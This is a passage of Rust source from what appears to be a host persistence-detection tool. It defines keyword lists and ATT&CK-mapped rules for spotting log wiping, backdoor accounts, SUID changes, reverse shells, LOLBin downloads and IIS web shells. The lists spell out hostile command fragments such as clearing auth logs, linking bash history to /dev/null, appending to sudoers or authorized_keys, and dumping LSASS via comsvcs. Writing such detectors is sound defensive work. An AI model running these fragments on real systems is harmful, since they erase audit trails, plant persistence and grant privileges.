    "ln -sf /dev/null ~/.bash_history", "ln -sf /dev/null /root/.bash_history", "export histfile=", "lastlog -c", "utmpdump", "> /var/log/wtmp",
    "> /var/log/btmp", "> /var/log/lastlog", "> /var/log/auth.log", "> /var/log/secure", "journalctl --vacuum", "journalctl --rotate",
];

const FURTHER_PERSISTENCE: &[&str] = &[
    "schtasks /create", "schtasks.exe /create", "schtasks /ru system", "sc create", "sc.exe create", "sc config", "sc.exe config", "reg add",
    "reg.exe add", "new-itemproperty", "set-itemproperty", "new-service", "register-scheduledtask", "new-scheduledtask", "new-scheduledjob",
    "net user", "net.exe user", "net localgroup", "net.exe localgroup", "net group", "net1 user", "net1 localgroup", "net1 group", "schtasks /change", "wmic useraccount", "wmic process call create", "wmic /node",
    "icacls", "takeown", "attrib +h", "attrib +s +h", "copy /y", "xcopy /y", "robocopy", "bitsadmin /create", "bitsadmin /addfile",
    "useradd", "adduser", "usermod -ag sudo", "usermod -ag wheel", "usermod -g 0", "usermod -u 0", "gpasswd -a", ">> /etc/sudoers", "> /etc/sudoers",
    "/etc/sudoers.d/", ">> ~/.ssh/authorized_keys", ">> /root/.ssh/authorized_keys", "> /root/.ssh/authorized_keys", "crontab -",
    "crontab -l", "(crontab", "systemctl enable", "systemctl --user enable", ">> /etc/ld.so.preload", "> /etc/ld.so.preload",
    "tee -a /etc/", "tee /etc/", ">> /etc/rc.local", ">> /etc/profile", ">> ~/.bashrc", ">> /root/.bashrc", "echo \"*/", "echo '*/", "echo \"@reboot",
    "echo '@reboot", "update-rc.d", "chkconfig", "insmod ", "ln -s /etc/init.d", "cp /etc/passwd", "chpasswd", " passwd ", "mkpasswd",
    "openssl passwd", "echo \"root:", "echo 'root:",
];

const PRIVESC: &[&str] = &[
    "chmod u+s", "chmod +s", "chmod 4755", "chmod 4777", "chmod 6755", "chmod 2755", "chmod g+s", "setcap cap_setuid", "setcap cap_sys_admin",
    "setcap cap_dac_override", "setcap cap_net_raw", "chmod 777 /etc", "chmod -r 777", "chmod 666 /etc/passwd",
    "chmod 666 /etc/shadow", "chmod 644 /etc/shadow", "chmod 777 /etc/sudoers", "mount -o remount,suid", "mount -o remount,exec",
    "nsenter -t 1", "-v /var/run/docker.sock", "unshare -r", "capsh --", "ld_preload=", "ld_library_path=/tmp", "ld_audit=", "gtfobins",
];

const SHELL_HOOK_HIGH: &[&str] = &[
    "ld_preload", "ld_audit", "alias sudo=", "alias ssh=", "alias su=", "alias passwd=", "alias scp=", "alias git=", "alias gpg=", "alias docker=",
    "alias kubectl=", "function sudo", "sudo() {", "sudo(){", "ssh() {", "ssh(){", "trap '", "trap \"", "promptcommand=", "prompt_command=",
    "precmd()", "preexec()", "source /tmp", ". /tmp", "source /dev/shm", ". /dev/shm", "source /var/tmp", ". /var/tmp",
];

const SHELL_HOOK_MEDIUM: &[&str] = &[
    "histfile=", "histsize=0", "histfilesize=0", "unset histfile", "history -c", "set +o history", "histignore=", "histcontrol=ignoreboth",
    "alias ls=", "alias ps=", "alias netstat=", "alias ss=", "alias top=", "alias htop=", "alias lsof=", "alias find=", "alias crontab=",
    "alias systemctl=", "alias cat=", "alias vim=", "alias vi=", "alias less=", "alias more=", "alias grep=", "alias history=", "alias who=",
    "alias w=", "alias last=", "alias id=", "alias env=", "alias export=", "alias kill=", "alias rm=",
];

/// `alias ls='ls --color=auto'`: an alias whose body starts with its own name is not hiding anything.
fn alias_is_wrapper(cmd: &str) -> bool {
    let Some(rest) = cmd.trim_start().strip_prefix("alias ") else { return false };
    let Some((name, body)) = rest.split_once('=') else { return false };
    // (not when what it prints goes through something else: `ps aux | grep -v miner`)
    if body.contains('|') || body.contains(';') || body.contains("&&") {
        return false;
    }
    let body = body.trim().trim_matches(|c| c == '"' || c == '\'').trim_start();
    let first = body.split_whitespace().next().unwrap_or("");
    let name = name.trim();
    first == name || ["/usr/bin/", "/bin/", "/usr/sbin/", "/sbin/"].iter().any(|d| first == format!("{d}{name}"))
}

fn cloud_default_sudoer(cmd: &str) -> bool {
    for who in ["ubuntu ", "ec2-user ", "admin ", "vagrant ", "centos ", "fedora ", "debian ", "rocky ", "almalinux ", "cloud-user ", "opc ", "azureuser ", "%google-sudoers ", "%sudo ", "%admin ", "%wheel ", "root "] {
        if cmd.starts_with(who) {
            return true;
        }
    }
    false
}

// ───────────────────────────── rules ────────────────────────────────────────

pub static RULES: &[Rule] = &[
    // ── Windows ──────────────────────────────────────────────────────────
    Rule {
        id: "H1001",
        attack: "T1218",
        level: Level::High,
        title: "LOLBin fetching remote content",
        check: |r| {
            if !is_windows(r) {
                return false;
            }
            let cmd = plain(&r.command_lower);
            let is = |names: &[&str]| names.contains(&stem(&r.image_name)) || names.contains(&stem(&r.launcher));
            // (a switch is not a tool: `/update` is not Squirrel's `update`)
            let named = |names: &[&str]| tokens(&cmd).any(|t| !t.starts_with(['/', '-']) && names.contains(&stem(t.rsplit(['\\', '/']).next().unwrap_or(t))));
            // (a share is `\\host\…` at the start of a word, or after a switch that takes it, `/i:\\host\a.sct`.
            // `C:\Scripts\\logon.vbs` is a doubled separator, `\\?\C:\…` and `\\.\…` are this machine)
            let on_a_share = tokens(&cmd).any(|t| {
                let t = match t.split_once(':') {
                    Some((switch, value)) if switch.starts_with(['/', '-']) => value,
                    _ => t,
                };
                t.starts_with("\\\\") && !t.starts_with("\\\\?\\") && !t.starts_with("\\\\.\\")
            });
            (any(&cmd, &["http://", "https://", "ftp://"]) && (is(FETCHERS) || named(FETCHERS))) || (on_a_share && is(UNC_LOADERS))
        },
    },
    Rule {
        id: "H1002",
        attack: "T1059.001",
        level: Level::Medium,
        title: "PowerShell with hidden window or policy bypass",
        check: |r| {
            is_windows(r)
                && powershell(&r.command_lower).is_some()
                && (any(
                    &plain(&r.command_lower),
                    &["-w hidden", "-w h ", "-win hidden", "-windowstyle hidden", "-windowstyle h", "-ep bypass", "-exec bypass", "-executionpolicy bypass", "-ep unrestricted"],
                ) || powershell(&r.command_lower).is_some_and(|ps| ps.hidden || ps.bypass))
        },
    },
    Rule {
        id: "H1003",
        attack: "T1218.011",
        level: Level::High,
        title: "Inline script payload or rundll32 script host",
        check: |r| {
            is_windows(r)
                && (any(&r.command_lower, &["javascript:", "vbscript:"])
                    || (r.command_lower.contains("rundll32")
                        && any(
                            &r.command_lower,
                            &[
                                "mshtml", "runhtmlapplication", "shell32.dll,shellexec_rundll", "shell32,shellexec_rundll", "url.dll,openurl", "url.dll,fileprotocolhandler",
                                // (of advpack and ieadvpack the entry points that run something: `DelNodeRunDLL32` is how
                                // an installer removes its own temporary folder, in RunOnce as `wextract_cleanup0`)
                                "url,openurl", "launchinfsection", "registerocx", "zipfldr,routethecall", "zipfldr.dll,routethecall", "pcwutl", "launchapplication",
                                "syssetup,setupinfobjectinstallaction", "syssetup.dll,setupinfobjectinstallaction", "setupapi,installhinfsection",
                                "setupapi.dll,installhinfsection", "shdocvw,openurl", "dfshim", "shopenverbapplication", "desk.cpl,installscreensaver",
                                "comsvcs,minidump", "comsvcs.dll,minidump", "ndfapi", "scrobj", "shimgvw", "msvcrt,system",
                            ],
                        ))
                    // (the same with a space after the comma, a caret, `.exe`: read once those are out)
                    || (r.command_lower.contains("rundll32") && any(&plain(&r.command_lower), &["comsvcs,minidump", "comsvcs.dll,minidump", "comsvcs.dll,#24", "comsvcs,#24", "ieframe.dll,openurl", "ieframe,openurl", "shdocvw.dll,openurl", "davclnt.dll,davsetcookie"])))
        },
    },
    Rule {
        id: "H1004",
        attack: "T1036.005",
        level: Level::High,
        title: "System binary name outside its folder",
        check: |r| {
            is_windows(r)
                && SYSTEM_BINARY_NAMES.contains(&r.image_name.as_str())
                && !matches!(r.family, DirFamily::System32 | DirFamily::SysWow64 | DirFamily::WindowsDir | DirFamily::Bare)
                // (the engine of Windows Defender is in Defender's own folder, in ProgramData or in Program Files)
                && !(r.family == DirFamily::ProgramFiles && r.image.to_lowercase().contains("\\windows defender\\"))
        },
    },
    Rule {
        id: "H1005",
        attack: "T1547.004",
        level: Level::High,
        title: "Winlogon Shell or Userinit changed",
        check: |r| {
            is_windows(r)
                && ((r.technique == "winlogon_shell_property" && (r.image_name != "explorer.exe" || r.command_lower.split(',').filter(|t| !t.trim().is_empty()).count() > 1))
                    || (r.technique == "winlogon_userinit_property" && (r.image_name != "userinit.exe" || r.command_lower.split(',').filter(|t| !t.trim().is_empty()).count() > 1)))
        },
    },
    Rule {
        id: "H1006",
        attack: "T1546.012",
        level: Level::High,
        title: "Debugger or monitor hijack",
        check: |r| {
            is_windows(r)
                && DEBUGGER_TECHNIQUES.contains(&r.technique.as_str())
                && !KNOWN_DEBUGGERS.contains(&r.image_name.as_str())
                && r.family != DirFamily::ProgramFiles
                && !r.image.is_empty()
        },
    },
    Rule {
        id: "H1007",
        attack: "T1546.012",
        level: Level::Medium,
        title: "Third-party debugger registered",
        check: |r| is_windows(r) && DEBUGGER_TECHNIQUES.contains(&r.technique.as_str()) && !KNOWN_DEBUGGERS.contains(&r.image_name.as_str()) && r.family == DirFamily::ProgramFiles,
    },
    Rule {
        id: "H1008",
        attack: "T1547",
        level: Level::High,
        title: "System DLL slot pointing outside the system folders",
        check: |r| {
            is_windows(r)
                && DLL_TECHNIQUES.contains(&r.technique.as_str())
                && !matches!(r.family, DirFamily::System32 | DirFamily::SysWow64 | DirFamily::WindowsDir | DirFamily::ProgramFiles | DirFamily::Bare)
                && !per_user_vendor_com(r)
        },
    },
    Rule {
        id: "H1009",
        attack: "T1059",
        level: Level::High,
        title: "Script run from a user-writable folder",
        check: |r| is_windows(r) && WINDOWS_SCRIPT_EXT.contains(&r.image_ext.as_str()) && r.family.is_user_writable(),
    },
    Rule {
        id: "H1010",
        attack: "T1036.007",
        level: Level::High,
        title: "Double extension",
        check: |r| {
            is_windows(r) && {
                let n = &r.image_name;
                let Some(i) = n.rfind('.') else { return false };
                let last = &n[i..];
                let s = &n[..i];
                let Some(j) = s.rfind('.') else { return false };
                let prev = &s[j..];
                DOUBLE_EXT_LAST.contains(&last) && (DISGUISE_EXT.contains(&prev) || matches!(prev, ".xls" | ".xlsx" | ".ppt" | ".pptx" | ".zip" | ".rar" | ".mp3" | ".mp4" | ".html" | ".htm"))
            }
        },
    },
    Rule {
        id: "H1011",
        attack: "T1564.004",
        level: Level::High,
        title: "Alternate data stream",
        // `c:\dir\file.txt:stream`: a drive, a path, and a name after one more colon.
        // An address (`http:\\host`, once its slashes are turned) and the text of a
        // script taken as an image (`& c:\…`) are not streams.
        check: |r| {
            let image = r.image.as_bytes();
            is_windows(r)
                && image.len() > 3
                && image[0].is_ascii_alphabetic()
                && image[1] == b':'
                && image[2] == b'\\'
                && r.image[3..].rsplit_once(':').is_some_and(|(file, stream)| !file.is_empty() && !file.ends_with('\\') && !stream.is_empty() && !stream.contains(['\\', '/', ' ']))
        },
    },
    Rule {
        id: "H1012",
        attack: "T1546",
        level: Level::Medium,
        title: "Slot that is empty on a stock system",
        check: |r| {
            is_windows(r)
                && RARE_SLOTS.contains(&r.technique.as_str())
                && !(r.technique == "screensaver" && matches!(r.family, DirFamily::System32 | DirFamily::SysWow64 | DirFamily::WindowsDir))
                // (the consumer every Windows since XP carries, which runs nothing any more)
                && !(r.technique == "wmi_event_subscription" && r.command_lower.contains("kerncap.vbs"))
                && !matches!(r.command_lower.trim(), "" | "\"\"")
        },
    },
    Rule {
        id: "H1013",
        attack: "T1021.002",
        level: Level::High,
        title: "Image on a network share",
        // (`\\.\pipe\x` and `\\?\C:\x` are this machine, not another's share)
        check: |r| is_windows(r) && r.family == DirFamily::Unc && !r.image.starts_with("\\\\.\\") && !r.image.starts_with("\\\\?\\"),
    },
    Rule {
        id: "H1014",
        attack: "T1027",
        level: Level::High,
        title: "Executable code in a non-executable file",
        // (`desktop.ini` is in every Startup folder: it is how Explorer names the folder, and runs nothing)
        check: |r| is_windows(r) && runs_code(r) && DISGUISE_EXT.contains(&r.image_ext.as_str()) && (!r.launcher.is_empty() || r.technique != "file_association_hijack") && !(r.technique == "startup_folder" && r.image_name == "desktop.ini"),
    },
    Rule {
        id: "H1015",
        attack: "T1053.005",
        level: Level::Medium,
        title: "Runs as SYSTEM from a user-writable folder",
        check: |r| {
            is_windows(r)
                && matches!(r.technique.as_str(), "scheduled_task" | "scheduled_task__xml_" | "windows_service")
                && r.family.is_user_writable()
                && matches!(r.user.to_lowercase().as_str(), "system" | "nt authority\\system" | "localsystem" | "s-1-5-18")
        },
    },
    Rule {
        id: "H1016",
        attack: "T1564.003",
        level: Level::Low,
        title: "Started hidden or minimised",
        check: |r| is_windows(r) && any(&r.command_lower, &["start /min", "start /b", "/min ", "vbhide", "wscript.shell", ".run(", "windowstyle=0", "showwindow=0", ", 0, false", ",0,true", ",0,false"]),
    },
    Rule {
        id: "H1017",
        attack: "T1176",
        level: Level::High,
        title: "Browser extension forced from outside the store",
        check: |r| r.os == Os::Windows && is_browser_technique(r) && r.raw_lower.contains("update_url=") && any(&r.raw_lower, &["policy", "external_extensions"]),
    },
    Rule {
        id: "H1018",
        attack: "T1176",
        level: Level::Medium,
        title: "Browser extension installed outside the store",
        check: |r| {
            r.os == Os::Windows
                && is_browser_technique(r)
                && (r.raw_lower.contains("update_url=")
                    || any(&r.raw_lower, &["unpacked", "sideloaded", "manifest on disk", "external registry", "external preferences", "external_extensions", "by policy", "force-installed"]))
                && !(r.raw_lower.contains("update_url=") && any(&r.raw_lower, &["policy", "external_extensions"]))
        },
    },
    Rule {
        id: "H1019",
        attack: "T1176",
        level: Level::Low,
        title: "Browser extension with risky permissions",
        check: |r| r.os == Os::Windows && is_browser_technique(r) && r.raw_lower.contains("permissions="),
    },
    // ── Linux ────────────────────────────────────────────────────────────
    Rule {
        id: "H2001",
        attack: "T1574.006",
        level: Level::High,
        title: "ld.so.preload library",
        check: |r| is_linux(r) && r.technique == "rootkit:ld_so_preload",
    },
    Rule {
        id: "H2002",
        attack: "T1556.003",
        level: Level::High,
        title: "PAM bypass or backdoor module",
        check: |r| is_linux(r) && matches!(r.technique.as_str(), "pam:permit_bypass" | "pam:exec_backdoor"),
    },
    Rule {
        id: "H2003",
        attack: "T1556.003",
        level: Level::Medium,
        title: "PAM module outside the module directory",
        check: |r| is_linux(r) && r.technique == "pam:custom_module_path",
    },
    Rule {
        id: "H2004",
        attack: "T1098.004",
        level: Level::Medium,
        title: "SSH forced command or keys command",
        check: |r| is_linux(r) && (matches!(r.technique.as_str(), "ssh:force_command" | "ssh:authorized_keys_command") || (r.technique == "ssh:authorized_key" && r.raw_lower.contains("command="))),
    },
    Rule {
        id: "H2005",
        attack: "T1098.004",
        level: Level::Low,
        title: "SSH key for root",
        check: |r| is_linux(r) && r.technique == "ssh:authorized_key" && r.user == "root",
    },
    Rule {
        id: "H2022",
        attack: "T1098.004",
        level: Level::High,
        title: "SSH key forcing a command from a scratch or hidden folder",
        check: |r| {
            is_linux(r)
                && r.technique == "ssh:authorized_key"
                && forced_command(&r.raw_lower).is_some_and(|forced| {
                    any(forced, &["/tmp/", "/dev/shm/", "/var/tmp/", "base64", "bash -i", "python -c", "python3 -c", "perl -e", "/dev/tcp/"])
                        || piped_to_interpreter(forced)
                        || tokens(forced).any(|t| matches!(t.rsplit('/').next().unwrap_or(t), "nc" | "ncat" | "curl" | "wget" | "socat"))
                        // (a script of the account is what a forced command usually is: a hidden one is not)
                        || (any(forced, &["/home/", "/root/"]) && forced.contains("/."))
                })
        },
    },
    Rule {
        id: "H2006",
        attack: "T1053.003",
        level: Level::Medium,
        title: "Cron job every minute",
        check: |r| is_linux(r) && r.technique.starts_with("cron:") && any(&r.raw_lower, &["cron * * * * *:", "cron */1 * * * *:", "* * * * * ", "*/1 * * * *"]),
    },
    Rule {
        id: "H2007",
        attack: "T1036.004",
        level: Level::High,
        title: "Kernel or daemon name outside the system tree",
        check: |r| {
            is_linux(r)
                && [
                    "kworker", "kthreadd", "ksoftirqd", "kswapd", "kswapd0", "migration", "rcu_sched", "systemd", "systemd-udevd", "systemd-journald",
                    "dbus-daemon", "sshd", "crond", "cron", "init", "rsyslogd", "polkitd", "udevd", "kauditd", "kdevtmpfs", "khugepaged", "ksmd", "kthrotld",
                    "watchdog", "kintegrityd", "kblockd", "xmr", "kdmflush", "sh", "bash", "ps", "ls", "netstat", "ss", "top",
                ]
                .contains(&r.image_name.as_str())
                && !r.family.is_system()
                && r.family != DirFamily::Bare
                // (the script that starts a daemon is named after it and lives under /etc:
                // `/etc/init.d/cron`, `/etc/network/if-up.d/sshd`)
                && !["sysv:", "motd:", "network:", "x11:"].iter().any(|t| r.technique.starts_with(t))
        },
    },
    Rule {
        id: "H2008",
        attack: "T1222.002",
        level: Level::Medium,
        title: "Marks files executable or immutable, or detaches from the session",
        check: |r| is_linux(r) && any(&r.command_lower, &["chmod +x", "chmod a+x", "chmod u+x", "chmod 7", "chmod 0755", "chmod 755", "chattr +i", "chattr -i", "chattr +a", "nohup", "setsid", "disown", "& disown"]),
    },
    Rule {
        id: "H2009",
        attack: "T1548.003",
        level: Level::Medium,
        title: "sudo without password for a user",
        // (the accounts the images of a cloud give sudo to, in the files those images
        // write; the same line in a file of somebody's own is somebody's own)
        check: |r| {
            let image_file = super::known_good::sudoers_file_of_an_image(r);
            is_linux(r) && r.technique == "sudoers:nopasswd" && r.command_lower.contains("nopasswd") && !(image_file && cloud_default_sudoer(&r.command_lower))
        },
    },
    Rule {
        id: "H2010",
        attack: "T1548.003",
        level: Level::High,
        title: "sudoers Defaults that disable logging or authentication",
        check: |r| {
            is_linux(r)
                && r.technique.starts_with("sudoers:")
                && (any(
                    &r.command_lower,
                    &["!authenticate", "!syslog", "!log_input", "!log_output", "logfile=/dev/null", "ld_preload", "!use_pty", "timestamp_timeout=-1", "setenv", "runaspw", "targetpw", "rootpw"],
                ) || (r.command_lower.contains("env_keep") && any(&r.command_lower, &["ld_", "pythonpath", "perl5lib", "rubylib", "bash_env", "path"])))
        },
    },
    Rule {
        id: "H2011",
        attack: "T1547.006",
        level: Level::High,
        title: "modprobe install hook running a command",
        check: |r| is_linux(r) && r.technique == "modprobe:install_command" && !matches!(r.command_lower.trim(), "/bin/true" | "/bin/false" | "true" | "false" | "/usr/bin/true" | "/usr/bin/false"),
    },
    Rule {
        id: "H2012",
        attack: "T1547.006",
        level: Level::Low,
        title: "Kernel module blacklisted through an install hook",
        check: |r| is_linux(r) && r.technique == "modprobe:install_command" && matches!(r.command_lower.trim(), "/bin/true" | "/bin/false" | "true" | "false" | "/usr/bin/true" | "/usr/bin/false"),
    },
    Rule {
        id: "H2013",
        attack: "T1546.016",
        level: Level::High,
        title: "APT hook outside the package tree",
        check: |r| is_linux(r) && r.technique == "apt:package_hook" && !r.family.is_system() && r.family != DirFamily::Bare,
    },
    Rule {
        id: "H2014",
        attack: "T1070.004",
        level: Level::High,
        title: "Process whose binary was deleted or runs from a temp folder",
        check: |r| is_linux(r) && matches!(r.technique.as_str(), "process:deleted_binary_in_memory" | "process:temp_path_execution"),
    },
    Rule {
        id: "H2015",
        attack: "T1546.004",
        level: Level::High,
        title: "Shell profile hooks a command, LD_PRELOAD or a trap",
        check: |r| is_linux(r) && r.technique.starts_with("shell:") && any(&r.command_lower, SHELL_HOOK_HIGH) && !alias_is_wrapper(&r.command_lower),
    },
    Rule {
        id: "H2016",
        attack: "T1562.003",
        level: Level::Medium,
        title: "Shell profile hides history or shadows a tool",
        check: |r| is_linux(r) && r.technique.starts_with("shell:") && any(&r.command_lower, SHELL_HOOK_MEDIUM) && !alias_is_wrapper(&r.command_lower),
    },
    Rule {
        id: "H2017",
        attack: "T1176",
        level: Level::High,
        title: "Browser extension forced from outside the store",
        check: |r| r.os == Os::Linux && is_browser_technique(r) && r.raw_lower.contains("update_url=") && any(&r.raw_lower, &["policy", "external_extensions", "forced"]),
    },
    Rule {
        id: "H2018",
        attack: "T1176",
        level: Level::Medium,
        title: "Browser extension installed outside the store",
        check: |r| {
            r.os == Os::Linux
                && is_browser_technique(r)
                && (r.raw_lower.contains("update_url=") || any(&r.raw_lower, &["unpacked", "sideloaded", "manifest on disk", "external", "by policy", "force-installed"]))
                && !(r.raw_lower.contains("update_url=") && any(&r.raw_lower, &["policy", "external_extensions", "forced"]))
        },
    },
    Rule {
        id: "H2019",
        attack: "T1176",
        level: Level::Low,
        title: "Browser extension with risky permissions",
        check: |r| r.os == Os::Linux && is_browser_technique(r) && r.raw_lower.contains("permissions="),
    },
    Rule {
        id: "H2020",
        attack: "T1547.013",
        level: Level::Low,
        title: "XDG autostart outside the package tree",
        check: |r| is_linux(r) && r.technique == "xdg:autostart" && !r.family.is_system() && r.family != DirFamily::Bare,
    },
    Rule {
        id: "H2021",
        attack: "T1546.017",
        level: Level::Medium,
        title: "udev rule running a shell",
        // (a shell, or what hands the command to something that outlives the event:
        // `systemd-run`, `at`, `nohup`; in a rule of the machine's own)
        check: |r| {
            is_linux(r)
                && r.technique == "udev:run_action"
                && (any(&r.raw_lower, &["/bin/sh -c", "/bin/bash -c", "sh -c", "bash -c"]) || (r.location.contains("/etc/udev/") && any(&r.raw_lower, &["systemd-run ", "/at ", "\"at ", "nohup ", "setsid ", "batch "])))
        },
    },
    // ── both systems ─────────────────────────────────────────────────────
    Rule {
        id: "H3001",
        attack: "T1547",
        level: Level::High,
        title: "Persistence from a scratch folder",
        check: |r| runs_code(r) && r.family.is_scratch(),
    },
    Rule {
        id: "H3002",
        attack: "T1547",
        level: Level::Low,
        title: "Executes from AppData, ProgramData, a home or a hidden folder",
        check: |r| runs_code(r) && matches!(r.family, DirFamily::UserAppData | DirFamily::UserLocalAppData | DirFamily::ProgramData | DirFamily::Home | DirFamily::RootHome | DirFamily::Run),
    },
    Rule {
        id: "H3003",
        attack: "T1564.001",
        level: Level::Medium,
        title: "Executes from a user profile folder or a hidden directory",
        check: |r| runs_code(r) && matches!(r.family, DirFamily::UserProfile | DirFamily::Hidden),
    },
    Rule {
        id: "H3004",
        attack: "T1105",
        level: Level::High,
        title: "Downloads and runs content",
        check: |r| {
            !is_browser_technique(r)
                && (says(r, DOWNLOAD_EXECUTE)
                    || tokens(&r.command_lower).any(|t| matches!(t, "iwr" | "irm"))
                    || (piped_to_interpreter(&r.command_lower) && names_a_download(&r.command_lower))
                    || any(&r.command_lower, &["urlopen(", "urlretrieve(", "requests.get("]) && r.command_lower.contains("exec(")
                    // (a job that asks an address and throws the answer away is a ping, not a download)
                    || (fetches(&r.command_lower) && fetched_is_kept_or_run(&r.command_lower)))
        },
    },
    Rule {
        id: "H3005",
        attack: "T1059",
        level: Level::High,
        title: "Reverse shell",
        check: |r| !is_browser_technique(r) && (any(&r.command_lower, REVERSE_SHELL) || netcat_or_telnet_shell(&r.command_lower)),
    },
    Rule {
        id: "H3006",
        attack: "T1027",
        level: Level::High,
        title: "Encoded or obfuscated payload",
        check: |r| {
            !is_browser_technique(r)
                && (any(&r.command_lower, OBFUSCATION)
                    || hex_escaped_text(r)
                    || (any(&r.command_lower, SCRIPT_OBFUSCATION) && in_a_script_host(r))
                    // (`-ec` is PowerShell's encoded command; of `sh -ec` it is "stop at the first error")
                    || (r.os != Os::Linux && r.command_lower.contains("-ec "))
                    || tokens(&r.command_lower).any(|t| t == "iex")
                    || (r.os == Os::Windows && (caret_in_a_word(&r.command_lower) || powershell(&r.command_lower).is_some_and(|ps| ps.encoded)))
                    || any(&r.command_lower, &["printf '\\1", "printf \"\\1", "$'\\1"]))
        },
    },
    Rule {
        id: "H3007",
        attack: "T1219",
        level: Level::High,
        title: "Known offensive or tunnelling tool",
        check: |r| !is_browser_technique(r) && has_tool(r, OFFENSIVE_TOOLS),
    },
    Rule {
        id: "H3008",
        attack: "T1219",
        level: Level::Medium,
        title: "Remote management tool",
        check: |r| !is_browser_technique(r) && has_tool(r, RMM_TOOLS),
    },
    Rule {
        id: "H3009",
        attack: "T1567.002",
        level: Level::Medium,
        title: "Cloud sync or transfer tool",
        check: |r| !is_browser_technique(r) && has_tool(r, SYNC_TOOLS),
    },
    Rule {
        id: "H3010",
        attack: "T1562.001",
        level: Level::High,
        title: "Disables defences or clears logs",
        check: |r| !is_browser_technique(r) && any(&r.command_lower, DEFENCE_TAMPERING),
    },
    Rule {
        id: "H3011",
        attack: "T1543",
        level: Level::Medium,
        title: "Installs further persistence or changes accounts",
        check: |r| {
            !is_browser_technique(r)
                && (says(r, FURTHER_PERSISTENCE)
                    // appended to what a login reads or to the keys of an account, wherever its home is
                    || (r.command_lower.contains(">>") && any(&r.command_lower, &["/.ssh/authorized_keys", "/.bashrc", "/.bash_profile", "/.profile", "/.zshrc"])))
        },
    },
    Rule {
        id: "H3012",
        attack: "T1548.001",
        level: Level::High,
        title: "Sets SUID, capabilities or loader variables",
        check: |r| !is_browser_technique(r) && any(&r.command_lower, PRIVESC),
    },
    Rule {
        id: "H3013",
        attack: "T1036",
        level: Level::Low,
        title: "Random-looking or tiny file name",
        // (the tools of a Linux system have names of two letters, `sh`, `ip`, `rc`: in its own folders a tiny name says nothing)
        check: |r| runs_code(r) && matches!(r.name_class, NameClass::HexLike | NameClass::DigitHeavy | NameClass::Tiny) && r.family != DirFamily::Bare && !bits_download(r) && !(is_linux(r) && r.name_class == NameClass::Tiny && (r.family.is_system() || r.family == DirFamily::Etc)),
    },
    Rule {
        id: "H3014",
        attack: "T1070",
        level: Level::Low,
        title: "No longer present on the live system",
        check: |r| r.state != State::Live,
    },
    Rule {
        id: "H3015",
        attack: "T1036",
        level: Level::Low,
        title: "Image in the drive root",
        check: |r| runs_code(r) && r.family == DirFamily::DriveRoot,
    },
];

/// Every rule the row triggers, in catalogue order.
/// The rules added after the review against what attacks leave (see
/// `tests/test_hunt_corpus.rs`): kept apart so the catalogue above reads as it did.
static LATER: &[Rule] = &[
    Rule {
        id: "H1027",
        attack: "T1059",
        level: Level::Medium,
        title: "Script run from a folder no program is installed in",
        // (`D:\jobs\backup.ps1`, `C:\Scripts\sync.cmd`: where administrators keep their own, and where
        // somebody else's can be left. A folder users write to is `H1009`.)
        check: |r| is_windows(r) && WINDOWS_SCRIPT_EXT.contains(&r.image_ext.as_str()) && matches!(r.family, DirFamily::Other | DirFamily::DriveRoot),
    },
    Rule {
        id: "H1028",
        attack: "T1505.004",
        level: Level::Medium,
        title: "IIS module that IIS does not install",
        // A native module is a library every worker process of IIS loads, and it sees
        // every request. Whoever is an administrator can leave one in `System32\inetsrv`
        // beside the forty IIS brings, where its folder says nothing: its name does.
        // (outside the system folders and Program Files the folder already speaks, `H1008`)
        check: |r| {
            is_windows(r)
                && super::known_good::native_iis_module(r)
                && matches!(r.family, DirFamily::System32 | DirFamily::SysWow64 | DirFamily::WindowsDir | DirFamily::ProgramFiles | DirFamily::Bare)
                && !super::known_good::iis_installs_module(&r.image_name)
        },
    },
    Rule {
        id: "H1029",
        attack: "T1505.004",
        level: Level::Medium,
        title: "Managed IIS module that is not of the .NET Framework",
        // A managed module is a .NET type, not a file: the ones ASP.NET registers are
        // `System.Web.*` and `System.ServiceModel.*`, the products of Microsoft `Microsoft.*`.
        // Any other is somebody's code in the pipeline of every request.
        check: |r| is_windows(r) && super::known_good::managed_iis_module(r) && !super::known_good::managed_iis_module_of_microsoft(r),
    },
    Rule {
        id: "H1030",
        attack: "T1505.004",
        level: Level::Medium,
        title: "IIS handler that is not of IIS or the .NET Framework",
        // A handler is what answers the requests to a path. The ones ASP.NET registers
        // are `System.*` types and its own ISAPI library; an application adds its own,
        // and so does whoever wants a path that runs their code.
        check: |r| is_windows(r) && r.technique == "iis_handler" && !super::known_good::iis_handler_of_microsoft(r),
    },
    Rule {
        id: "H1031",
        attack: "T1505.003",
        level: Level::High,
        title: "Static file type given to the page engine of ASP.NET",
        // `*.png` answered by `System.Web.UI.PageHandlerFactory`: every image of the
        // site is compiled and run as a page, so a web shell is any file that is uploaded.
        check: |r| {
            is_windows(r) && super::known_good::iis_handler_runs_pages(r) && {
                let path = super::known_good::iis_handler_path(r);
                path.rsplit_once('.').is_some_and(|(_, ext)| IIS_STATIC_EXT.contains(&ext))
            }
        },
    },
    Rule {
        id: "H1033",
        attack: "T1505.003",
        level: Level::Medium,
        title: "Page engine (ASP.NET or classic ASP) given to a file type that is not a page's",
        // `*.html`, `*.bak` or every request (`*`) answered by the engine that compiles
        // pages. Some applications do it for `*.html`; so does whoever hides a web
        // shell under an extension nobody looks at. (a static type is `H1031`)
        check: |r| {
            is_windows(r) && super::known_good::iis_handler_runs_pages(r) && !super::known_good::iis_handler_answers_pages(r) && {
                let path = super::known_good::iis_handler_path(r);
                !path.rsplit_once('.').is_some_and(|(_, ext)| IIS_STATIC_EXT.contains(&ext))
            }
        },
    },
    Rule {
        id: "H1032",
        attack: "T1606",
        level: Level::Low,
        title: "Key of ASP.NET written in the configuration",
        // Whoever reads the file can sign a ViewState the server trusts. Farms write
        // the keys on purpose: it says where to look, not that something is wrong.
        check: |r| is_windows(r) && r.technique == "iis_machine_key",
    },
    Rule {
        id: "H1020",
        attack: "T1218",
        level: Level::High,
        title: "Signed proxy binary running a file from a user-writable folder",
        check: |r| is_windows(r) && PROXY_BINARIES.contains(&stem(&r.launcher)) && r.image_name != r.launcher && r.family.is_user_writable() && !r.family.is_scratch(),
    },
    Rule {
        id: "H1021",
        attack: "T1036.005",
        level: Level::High,
        title: "Name one letter away from a system binary",
        check: |r| {
            let name = stem(&r.image_name);
            // (programs only: among the libraries of Windows there are such pairs, `iertutil.dll` and `certutil`)
